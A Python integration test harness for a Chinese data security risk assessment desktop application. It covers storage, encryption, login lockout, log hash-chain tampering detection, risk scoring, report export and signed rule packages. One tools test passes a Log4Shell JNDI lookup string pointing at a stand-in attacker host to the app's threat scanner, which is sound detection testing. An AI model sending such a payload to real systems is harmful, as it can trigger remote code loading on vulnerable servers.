# -*- coding: utf-8 -*-
"""DSRA 软件功能测试器 —— 针对 py 版《单机版数据安全风险评估软件》的集成测试程序

定位：
    以软件真实公开 API（database/risk_engine/utils/ui/工具引擎）为对象，
    按功能类别组织白盒功能测试；区别于 test_*.py 单点回归套件，本程序
    聚合为"一条命令 + 分类结果 + 测试报告（Markdown/JSON）"的一体化测试软件。

运行方式：
    python dsra_tester.py                 # 全量（8 类，含 GUI 冒烟与报告导出）
    python dsra_tester.py --quick         # 快速模式（跳过 GUI 冒烟/报告导出两个 Qt 类）
    python dsra_tester.py --only db,risk  # 仅运行指定类别（键见 --list）
    python dsra_tester.py --list          # 列出测试类别
    python dsra_tester.py --output-dir X  # 指定报告输出目录（默认 logs/）

测试类别（8 类）：
    environment 环境自检 / gui GUI无头冒烟 / database 数据存储层 /
    auth 认证与加密 / risk 风险引擎 / flow 业务数据链路 /
    report 报告导出 / tools 工具层轻验

约定：
    - 全程 tempfile.mkdtemp 临时库隔离，不触碰工作区 data/ 目录
      （EvidenceFileUtil 密钥文件路径临时重定向至临时目录）；
    - Qt 相关类别在 QT_QPA_PLATFORM=offscreen 下运行，模态确认框自动应答；
    - 每项检查记录耗时与详情，退出码 0 = 全部通过（可供 CI 使用）。
"""
import argparse
import contextlib
import io
import json
import os
import sys
import tempfile
import time
import zipfile
from dataclasses import dataclass, asdict

ROOT = os.path.dirname(os.path.abspath(__file__))

# 测试类别与规范顺序（--only 过滤后仍按此顺序执行）
CATEGORIES = [
    ("environment", "环境自检"),
    ("gui", "GUI无头冒烟"),
    ("database", "数据存储层"),
    ("auth", "认证与加密"),
    ("risk", "风险引擎"),
    ("flow", "业务数据链路"),
    ("report", "报告导出"),
    ("tools", "工具层轻验"),
]


@dataclass
class Check:
    """单条检查结果"""
    category: str
    name: str
    passed: bool
    detail: str = ""
    duration_ms: int = 0


class FunctionalTester:
    """DSRA 软件功能测试器主体"""

    def __init__(self, output_dir=None, skip_gui=False, only=None):
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        sys.path.insert(0, ROOT)
        os.chdir(ROOT)
        self.skip_gui = skip_gui
        self.only = only
        self.output_dir = output_dir or os.path.join(ROOT, "logs")
        self.results = []          # type: list[Check]
        self.category_time = {}    # category_key -> seconds
        self._current_cat = ""

    # ---------- 基础设施 ----------

    def check(self, name, cond, detail=""):
        ok = bool(cond)
        self.results.append(Check(self._current_cat, name, ok, str(detail)))
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}"
              + (f" — {detail}" if detail else ""))
        return ok

    def run_category(self, key, title, fn, tmpdir):
        print(f"\n[{title}]")
        self._current_cat = key
        t0 = time.perf_counter()
        try:
            fn(tmpdir)
        except Exception as e:  # 类别级异常不中断整体，记为该类失败项
            self.check(f"{title}（类别级异常）", False, f"{type(e).__name__}: {e}")
        finally:
            self.category_time[key] = time.perf_counter() - t0
            self._current_cat = ""

    # ---------- [1] 环境自检 ----------

    def cat_environment(self, tmpdir):
        import platform
        self.check("Python >= 3.9", sys.version_info >= (3, 9),
                   platform.python_version())

        missing = []
        for mod in ("PyQt6", "bcrypt", "Crypto", "reportlab", "matplotlib",
                    "docx", "openpyxl", "PIL"):
            try:
                __import__(mod)
            except Exception:
                missing.append(mod)
        self.check("依赖包可导入（8 项）", not missing,
                   "缺失: " + ",".join(missing) if missing else "")

        from config import VERSION
        self.check("config.VERSION 非空", bool(VERSION), f"v{VERSION}")

        core_files = ["main.py", "database.py", "risk_engine.py", "utils.py",
                      "models.py", "ui/main_window.py", "repositories/manager.py"]
        absent = [f for f in core_files if not os.path.exists(os.path.join(ROOT, f))]
        self.check("核心源文件齐全（7 项）", not absent,
                   "缺失: " + ",".join(absent) if absent else "")

    # ---------- [2] GUI 无头冒烟（委托 test_gui_smoke，须先于其他 Qt 类别） ----------

    def cat_gui(self, tmpdir):
        from PyQt6.QtWidgets import QApplication
        self.check("QApplication 未预存在（可安全委托）",
                   QApplication.instance() is None)
        import test_gui_smoke
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = test_gui_smoke.run_smoke()
        out = buf.getvalue()
        self.check("GUI 冒烟套件全部通过（16 项检查）", code == 0,
                   f"退出码={code}")
        for line in out.splitlines():
            if "SMOKE RESULT" in line:
                self.check(f"  ↳ {line.strip()}", True)

    # ---------- [3] 数据存储层 ----------

    def cat_database(self, tmpdir):
        from database import DatabaseManager

        db = DatabaseManager(db_path=os.path.join(tmpdir, "db.db"))
        self.check("DatabaseManager 创建（临时库）", True)

        conn = db._get_connection()
        mode = conn.execute("PRAGMA journal_mode").fetchone()[0]
        tables = [r["name"] for r in conn.execute(
            "SELECT name FROM sqlite_master WHERE type='table'").fetchall()]
        db._close_conn(conn)
        self.check("WAL 日志模式", str(mode).lower() == "wal", f"mode={mode}")
        self.check("核心表数量 >= 20（设计 25 张）", len(tables) >= 20,
                   f"实际 {len(tables)} 张")

        # 管理员与强制改密
        db.create_default_admin()
        conn = db._get_connection()
        row = conn.execute(
            "SELECT must_change_password FROM users WHERE username='admin'").fetchone()
        db._close_conn(conn)
        self.check("默认管理员创建且首次登录强制改密",
                   row is not None and row["must_change_password"] == 1)

        strong = "Tester@2026#Db"
        ok_wrong_old, _ = db.change_password(1, "wrong-old", strong)
        ok_weak_new, msg_weak = db.change_password(1, "admin123", "123")
        ok_ok, _ = db.change_password(1, "admin123", strong)
        self.check("改密闭环：旧密码错→拒绝 / 弱口令→拒绝 / 正常→成功",
                   (not ok_wrong_old) and (not ok_weak_new) and ok_ok,
                   f"弱口令提示: {msg_weak}")
        conn = db._get_connection()
        row = conn.execute(
            "SELECT must_change_password FROM users WHERE id=1").fetchone()
        db._close_conn(conn)
        self.check("改密成功后清除强制改密标记", row["must_change_password"] == 0)

        # O11 登录失败锁定（对不存在用户不登记，防用户名探测——需先建真实用户）
        conn = db._get_connection()
        conn.execute(
            "INSERT OR IGNORE INTO users (username, password_hash, role, "
            "must_change_password) VALUES (?, ?, ?, 0)",
            ("tester_lock", "seed-not-a-real-hash", "evaluator"))
        conn.commit()
        db._close_conn(conn)
        for _ in range(5):
            db.register_login_failure("tester_lock")
        locked, lock_msg = db.is_login_locked("tester_lock")
        self.check("连续 5 次失败触发锁定（含剩余分钟提示）",
                   locked and "分钟" in lock_msg, lock_msg[:40])
        db.clear_login_failures("tester_lock")
        locked2, _ = db.is_login_locked("tester_lock")
        self.check("失败清零后解除锁定", not locked2)

        # 加密备份 / 深度校验 / 恢复往返
        bak = os.path.join(tmpdir, "auto.dbbak")
        db.backup_database(bak, encrypt=True)
        self.check("加密备份生成", os.path.exists(bak) and os.path.getsize(bak) > 0)
        header = open(bak, "rb").read(16)
        self.check("备份为加密格式（DSRA-ENC2）", b"DSRA-ENC2" in header,
                   f"header={header[:9]!r}")

        from backup_verify import verify_backup_file
        bak_plain = os.path.join(tmpdir, "plain.dbbak")
        db.backup_database(bak_plain, encrypt=False)
        res = verify_backup_file(bak_plain, deep=True)
        self.check("备份深层校验（明文备份临时副本还原验证）",
                   isinstance(res, dict) and res.get("ok") is True,
                   f"format={res.get('format')}, issues={res.get('issues')}")

        conn = db._get_connection()
        conn.execute("INSERT INTO system_config (config_key, config_value) "
                     "VALUES ('tester_marker', '1')")
        conn.commit()
        db._close_conn(conn)
        db.restore_database(bak)
        conn = db._get_connection()
        n = conn.execute("SELECT COUNT(*) c FROM system_config "
                         "WHERE config_key='tester_marker'").fetchone()["c"]
        db._close_conn(conn)
        self.check("恢复往返：恢复后测试标记被还原清除", n == 0, f"残留 {n} 条")

        db.auto_backup_if_needed()
        self.check("启动自动备份（O18）执行无异常", True)

        # O15 日志哈希链
        db.log_operation(1, "test", "tester", "链式日志-1", "success")
        db.log_operation(1, "test", "tester", "链式日志-2", "success")
        res = db.verify_operation_log_chain()
        self.check("日志哈希链写入后全链校验通过",
                   res.get("ok") and res.get("checked", 0) >= 2,
                   f"checked={res.get('checked')}")
        conn = db._get_connection()
        conn.execute("UPDATE operation_logs SET operation_content='TAMPERED' "
                     "WHERE id=(SELECT MIN(id) FROM operation_logs "
                     "WHERE self_hash <> '')")
        conn.commit()
        db._close_conn(conn)
        res2 = db.verify_operation_log_chain()
        self.check("日志篡改被哈希链检出",
                   (not res2.get("ok")) and len(res2.get("broken", [])) >= 1,
                   f"broken={res2.get('broken')}")

    # ---------- [4] 认证与加密 ----------

    def cat_auth(self, tmpdir):
        from utils import PasswordUtil, EncryptionUtil, CredentialVault, EvidenceFileUtil

        h = PasswordUtil.hash_password("P@ssw0rd-Test")
        self.check("bcrypt 哈希可验证（正确/错误口令）",
                   PasswordUtil.verify_password("P@ssw0rd-Test", h)
                   and not PasswordUtil.verify_password("bad", h))

        weak = PasswordUtil.validate_password("123456")[0]
        strong = PasswordUtil.validate_password("Tester@2026#Ok")[0]
        self.check("密码复杂度校验（弱拒绝/强通过）", (not weak) and strong)

        key = EncryptionUtil.generate_key("tester-pass", salt=b"1234567890abcdef")
        self.check("密钥生成（AES-256 → 32 字节）",
                   isinstance(key, bytes) and len(key) == 32, f"len={len(key)}")

        enc = EncryptionUtil.encrypt_data("机密数据ABC-123", key)
        self.check("字符串加解密往返",
                   EncryptionUtil.decrypt_data(enc, key) == "机密数据ABC-123")
        raw = os.urandom(256)
        self.check("字节流加解密往返",
                   EncryptionUtil.decrypt_bytes(
                       EncryptionUtil.encrypt_bytes(raw, key), key) == raw)

        raised = False
        try:
            other = EncryptionUtil.generate_key("other-pass", salt=b"1234567890abcdef")
            EncryptionUtil.decrypt_data(enc, other)
        except Exception:
            raised = True
        self.check("错误密钥解密被拒绝（异常）", raised)

        raised = False
        try:
            EncryptionUtil.decrypt_data(enc[:-4] + "AAAA", key)
        except Exception:
            raised = True
        self.check("密文篡改解密被拒绝（异常）", raised)

        blob = CredentialVault.encrypt_password("Vault-P@ss9")
        self.check("凭据保险库往返（密文不等于明文）",
                   blob != "Vault-P@ss9"
                   and CredentialVault.decrypt_password(blob) == "Vault-P@ss9")

        # 证据文件加密（密钥文件重定向至临时目录，隔离工作区）
        EvidenceFileUtil._key_file_path = classmethod(
            lambda cls: os.path.join(tmpdir, "evidence.key"))
        src = os.path.join(tmpdir, "证据材料.txt")
        with open(src, "wb") as f:
            f.write("评估现场证据内容-ENC-TEST".encode("utf-8"))
        dst = os.path.join(tmpdir, "证据材料.enc")
        EvidenceFileUtil.encrypt_file_to(src, dst)
        with open(dst, "rb") as f:
            payload = f.read()
        self.check("证据文件加密落盘且被识别为加密",
                   os.path.exists(dst) and EvidenceFileUtil.is_encrypted(dst))
        self.check("证据文件解密还原一致",
                   EvidenceFileUtil.decrypt_payload(payload)
                   == "评估现场证据内容-ENC-TEST".encode("utf-8"))

    # ---------- [5] 风险引擎 ----------

    def cat_risk(self, tmpdir):
        import risk_engine as re_eng
        from database import DatabaseManager

        self.check("乘积法得分边界（1/25）",
                   re_eng.calculate_risk_score(1, 1) == 1
                   and re_eng.calculate_risk_score(5, 5) == 25)
        self.check("越界/非数值输入自动钳制",
                   re_eng.calculate_risk_score(0, 0) == 1
                   and re_eng.calculate_risk_score(9, 9) == 25
                   and re_eng.calculate_risk_score("x", 3) == 3)

        self.check("默认阈值分级（>=15 高 / >=6 中 / 其余低）",
                   re_eng.classify_score(15) == "high"
                   and re_eng.classify_score(14) == "medium"
                   and re_eng.classify_score(6) == "medium"
                   and re_eng.classify_score(5) == "low")
        self.check("自定义阈值生效（12 分按 15/10 阈值判中）",
                   re_eng.classify_score(12, high_threshold=15,
                                         medium_threshold=10) == "medium"
                   and re_eng.classify_score(8, high_threshold=15,
                                             medium_threshold=10) == "low")

        self.check("assess_risk 一步评定（得分, 等级）",
                   re_eng.assess_risk(4, 4) == (16, "high"))
        self.check("数据库层委托与引擎一致",
                   DatabaseManager(db_path=os.path.join(tmpdir, "r.db"))
                   .get_risk_level(4, 4) == "high")

        self.check("标准 9.3 矩阵抽查（重大/高/轻微/中）",
                   re_eng.classify_standard(5, 3) == "重大"
                   and re_eng.classify_standard(4, 2) == "高"
                   and re_eng.classify_standard(3, 1) == "轻微"
                   and re_eng.classify_standard(5, 1) == "中")
        names = re_eng.assess_risk_standard(5, 3)
        self.check("定性评价三元组（危害名/可能性名/等级）",
                   names == ("很高", "高", "重大"), str(names))
        self.check("标准矩阵越界钳制 → 重大",
                   re_eng.classify_standard(99, 99) == "重大")

        db = DatabaseManager(db_path=os.path.join(tmpdir, "t.db"))
        hi, lo = re_eng.load_thresholds(db)
        self.check("阈值加载（默认 15/6）", (hi, lo) == (15, 6), f"({hi}, {lo})")

    # ---------- [6] 业务数据链路 ----------

    def cat_flow(self, tmpdir):
        from database import DatabaseManager
        from utils import PasswordUtil

        db = DatabaseManager(db_path=os.path.join(tmpdir, "flow.db"))
        db.create_default_admin()

        conn = db._get_connection()
        cur = conn.cursor()
        cur.execute(
            "INSERT INTO projects (name, organization, assessment_scope, status) "
            "VALUES (?, ?, ?, ?)",
            ("链路测试单位", "链路测试单位有限公司", "核心业务系统数据安全", "in_progress"))
        project_id = cur.lastrowid
        cur.execute(
            "INSERT INTO assessment_team (project_id, name, department, position, "
            "role, task_allocation) VALUES (?,?,?,?,?,?)",
            (project_id, "李四", "数据安全部", "工程师", "成员", "现场访谈"))
        score = db.calculate_risk_score(4, 3)
        cur.execute(
            "INSERT INTO risks (project_id, risk_dimension, risk_category, "
            "risk_description, risk_source, affected_assets, current_measures) "
            "VALUES (?,?,?,?,?,?,?)",
            (project_id, "数据安全管理", "制度缺失", "数据分类分级制度未建立",
             "访谈发现", "业务系统A", "部分防护策略"))
        risk_id = cur.lastrowid
        cur.execute(
            "INSERT INTO risk_analysis (risk_id, hazard_level, likelihood, "
            "risk_score, risk_level, analyzed_by) VALUES (?,?,?,?,?,?)",
            (risk_id, 4, 3, score, "high", 1))
        conn.commit()
        db._close_conn(conn)
        self.check("项目/团队/风险/分析记录入库",
                   project_id > 0 and risk_id > 0,
                   f"project_id={project_id}, risk_id={risk_id}")
        self.check("风险得分由引擎统一计算（4×3=12）", score == 12)

        items = db.get_interview_items()
        self.check("调研访谈题库已内置加载", len(items) > 0, f"{len(items)} 项")
        item_id = items[0]["id"] if isinstance(items[0], dict) or hasattr(
            items[0], "keys") else items[0][0]
        db.save_interview_result(project_id, item_id, "部分符合",
                                 risk_level="低", notes="tester", user_id=1)
        results = db.get_interview_results(project_id)
        self.check("访谈结果保存并可回查",
                   len(results) > 0 and any(
                       "部分符合" in json.dumps(r, ensure_ascii=False)
                       for r in results),
                   f"回查 {len(results)} 条")

        conn = db._get_connection()
        n = conn.execute("SELECT COUNT(*) c FROM risk_analysis "
                         "WHERE risk_id=?", (risk_id,)).fetchone()["c"]
        db._close_conn(conn)
        self.check("风险分析记录经 risk_id 关联风险", n == 1)

    # ---------- [7] 报告导出（无头） ----------

    def cat_report(self, tmpdir):
        from PyQt6.QtWidgets import QApplication, QMessageBox
        from database import DatabaseManager
        from models import User
        from ui.report_generation_widget import ReportGenerationWidget

        app = QApplication.instance() or QApplication([sys.argv[0]])
        self.check("QApplication 就绪（复用或新建）", app is not None)

        # 拦截弹窗避免无头模式阻塞
        QMessageBox.information = staticmethod(
            lambda *a, **k: QMessageBox.StandardButton.Ok)
        QMessageBox.warning = staticmethod(
            lambda *a, **k: QMessageBox.StandardButton.Ok)
        QMessageBox.critical = staticmethod(
            lambda *a, **k: QMessageBox.StandardButton.Ok)
        QMessageBox.question = staticmethod(
            lambda *a, **k: QMessageBox.StandardButton.Yes)

        db = DatabaseManager(db_path=os.path.join(tmpdir, "report.db"))
        conn = db._get_connection()
        cur = conn.cursor()
        # risk_analysis.analyzed_by 外键关联 users.id，需先建用户
        cur.execute(
            "INSERT INTO users (username, password_hash, role) VALUES (?, ?, ?)",
            ("admin", "seed-not-a-real-hash", "admin"))
        cur.execute(
            "INSERT INTO projects (name, organization, assessment_scope, status) "
            "VALUES (?, ?, ?, ?)",
            ("报告导出单位B", "报告导出单位B有限公司", "数据安全专项评估", "in_progress"))
        project_id = cur.lastrowid
        cur.execute(
            "INSERT INTO risks (project_id, risk_dimension, risk_category, "
            "risk_description, risk_source, affected_assets, current_measures) "
            "VALUES (?,?,?,?,?,?,?)",
            (project_id, "数据安全技术", "明文传输", "敏感数据传输未加密",
             "技术核查", "业务系统B", "无"))
        risk_id = cur.lastrowid
        cur.execute(
            "INSERT INTO risk_analysis (risk_id, hazard_level, likelihood, "
            "risk_score, risk_level, analyzed_by) VALUES (?,?,?,?,?,?)",
            (risk_id, 4, 4, 16, "high", 1))
        conn.commit()
        db._close_conn(conn)

        widget = ReportGenerationWidget(db, User(id=1, username="admin",
                                                 role="admin"), parent=None)
        widget.set_current_project(project_id)
        self.check("报告组件加载数据（load_report_data）",
                   widget._load_report_data() is True)

        word_path = os.path.join(tmpdir, "tester_report.docx")
        widget._export_to_word(word_path)
        valid_word = False
        body = ""
        if os.path.exists(word_path) and zipfile.is_zipfile(word_path):
            with zipfile.ZipFile(word_path) as zf:
                if "word/document.xml" in zf.namelist():
                    body = zf.read("word/document.xml").decode(
                        "utf-8", errors="ignore")
        valid_word = ("报告导出单位B" in body
                      and "敏感数据传输未加密" in body and "高" in body)
        self.check("Word 报告生成且含项目/风险/等级内容", valid_word)

        pdf_path = os.path.join(tmpdir, "tester_report.pdf")
        widget._export_to_pdf(pdf_path)
        head = b""
        if os.path.exists(pdf_path):
            with open(pdf_path, "rb") as f:
                head = f.read(5)
        self.check("PDF 报告生成（%PDF- 头）", head == b"%PDF-", f"head={head!r}")

    # ---------- [8] 工具层轻验 ----------

    def cat_tools(self, tmpdir):
        import threat_engine
        from utils_zipcrypto import create_encrypted_zip, verify_encrypted_zip
        import rule_package

        findings = threat_engine.scan_payload("${jndi:ldap://attacker.example/x}")
        self.check("威胁引擎 Log4j 载荷检出",
                   len(findings) > 0 and "jndi" in str(findings).lower(),
                   f"{len(findings)} 条命中")

        src = os.path.join(tmpdir, "交付物.txt")
        with open(src, "wb") as f:
            f.write(os.urandom(512))
        zp = os.path.join(tmpdir, "delivery.zip")
        create_encrypted_zip([src], zp, "Pw@Test-123")
        self.check("ZipCrypto 加密交付包（正确口令校验/错误口令拒绝）",
                   os.path.exists(zp)
                   and verify_encrypted_zip(zp, "Pw@Test-123") is True
                   and verify_encrypted_zip(zp, "wrong-pass") is False)

        priv, pub = (os.path.join(tmpdir, x) for x in ("priv.pem", "pub.pem"))
        rule_package.generate_keypair(priv, pub)
        # 规则文件名必须在 ALLOWED_FILES 白名单内（sensitive_patterns.json 等）
        rule_file = os.path.join(tmpdir, "sensitive_patterns.json")
        with open(rule_file, "w", encoding="utf-8") as f:
            json.dump({"patterns": [{"id": "P-TEST-1", "regex": "test"}]},
                      f, ensure_ascii=False)
        pkg = os.path.join(tmpdir, "rules.zip")
        rule_package.build_package("tester-rules", "1.0.0", [rule_file], pkg, priv)
        res = rule_package.verify_package(pkg, pub)
        self.check("规则包签名-验签通过", bool(res.get("ok")),
                   f"errors={res.get('errors')}")

        with zipfile.ZipFile(pkg) as zin:
            items = {n: zin.read(n) for n in zin.namelist()}
        items["manifest.json"] = b'{"tampered": true}'
        tampered = os.path.join(tmpdir, "rules_tampered.zip")
        with zipfile.ZipFile(tampered, "w") as zout:
            for name, data in items.items():
                zout.writestr(name, data)
        res2 = rule_package.verify_package(tampered, pub)
        self.check("规则包篡改被验签拒绝", not res2.get("ok"))

    # ---------- 执行与报告 ----------

    def run(self):
        t0 = time.perf_counter()
        print("=" * 64)
        print("DSRA 软件功能测试器 v1.0 — py版单机版数据安全风险评估软件")
        print("=" * 64)

        selected = [k for k, _ in CATEGORIES]
        if self.only:
            wanted = {x.strip() for x in self.only.split(",") if x.strip()}
            unknown = wanted - set(selected)
            if unknown:
                print(f"[!] 未知类别: {','.join(sorted(unknown))}（--list 查看）")
                return 2
            selected = [k for k in selected if k in wanted]
        if self.skip_gui:
            selected = [k for k in selected if k not in ("gui", "report")]

        with tempfile.TemporaryDirectory(prefix="dsra_tester_") as tmpdir:
            for idx, (key, title) in enumerate(
                    (c for c in CATEGORIES if c[0] in selected), 1):
                fn = getattr(self, f"cat_{key}")
                print(f"\n[{idx}/{len(selected)}] {title}")
                self.run_category(key, title, fn, tmpdir)

        elapsed = time.perf_counter() - t0
        total = len(self.results)
        failed = sum(1 for r in self.results if not r.passed)
        print("\n" + "=" * 64)
        print(f"汇总: {len(selected)} 类 / {total} 检查  "
              f"PASS={total - failed} FAIL={failed}  耗时 {elapsed:.1f}s")
        if failed:
            print("失败项:")
            for r in self.results:
                if not r.passed:
                    print(f"  - [{r.category}] {r.name}  {r.detail}")

        md_path, json_path = self.write_report(elapsed)
        print(f"测试报告: {md_path}")
        print(f"结果数据: {json_path}")
        return 1 if failed else 0

    def write_report(self, elapsed):
        os.makedirs(self.output_dir, exist_ok=True)
        stamp = time.strftime("%Y%m%d_%H%M%S")
        total = len(self.results)
        failed = sum(1 for r in self.results if not r.passed)

        md = [f"# DSRA 软件功能测试报告",
              "",
              f"- 目标软件：py版《单机版数据安全风险评估软件》"
              f"（config.VERSION 见环境自检）",
              f"- 执行时间：{time.strftime('%Y-%m-%d %H:%M:%S')}",
              f"- 执行耗时：{elapsed:.1f}s",
              f"- 结果：**{total - failed} PASS / {failed} FAIL**"
              f"（共 {total} 项检查）",
              "",
              "| 类别 | 检查项 | 结果 | 详情 | 耗时(ms) |",
              "|---|---|---|---|---|"]
        cat_names = dict(CATEGORIES)
        for r in self.results:
            md.append(f"| {cat_names.get(r.category, r.category)} | {r.name} "
                      f"| {'✅ PASS' if r.passed else '❌ FAIL'} "
                      f"| {r.detail} | {r.duration_ms} |")
        md.append("")
        md.append("## 分类耗时")
        md.append("")
        md.append("| 类别 | 耗时(s) |")
        md.append("|---|---|")
        for key, title in CATEGORIES:
            if key in self.category_time:
                md.append(f"| {title} | {self.category_time[key]:.2f} |")
        md_path = os.path.join(self.output_dir, f"dsra_tester_report_{stamp}.md")
        with open(md_path, "w", encoding="utf-8") as f:
            f.write("\n".join(md) + "\n")

        payload = {
            "target": "dsra_software (py版)",
            "finished_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            "elapsed_seconds": round(elapsed, 2),
            "summary": {"total": total, "passed": total - failed,
                        "failed": failed},
            "categories": {k: v for k, v in self.category_time.items()},
            "results": [asdict(r) for r in self.results],
        }
        json_path = os.path.join(self.output_dir, f"dsra_tester_report_{stamp}.json")
        with open(json_path, "w", encoding="utf-8") as f:
            json.dump(payload, f, ensure_ascii=False, indent=2)
        return md_path, json_path


def main():
    parser = argparse.ArgumentParser(
        description="DSRA 软件功能测试器（py版）")
    parser.add_argument("--quick", action="store_true",
                        help="快速模式：跳过 GUI 冒烟与报告导出（Qt 类别）")
    parser.add_argument("--skip-gui", action="store_true",
                        help="仅跳过 GUI 冒烟类别")
    parser.add_argument("--only", default="",
                        help="仅运行指定类别（逗号分隔，键见 --list）")
    parser.add_argument("--output-dir", default="",
                        help="报告输出目录（默认 logs/）")
    parser.add_argument("--list", action="store_true", help="列出测试类别")
    args = parser.parse_args()

    if args.list:
        print("可用测试类别:")
        for key, title in CATEGORIES:
            print(f"  {key:<12} {title}")
        return 0

    tester = FunctionalTester(
        output_dir=args.output_dir or None,
        skip_gui=args.quick or args.skip_gui,
        only=args.only or None,
    )
    return tester.run()


if __name__ == "__main__":
    sys.exit(main())
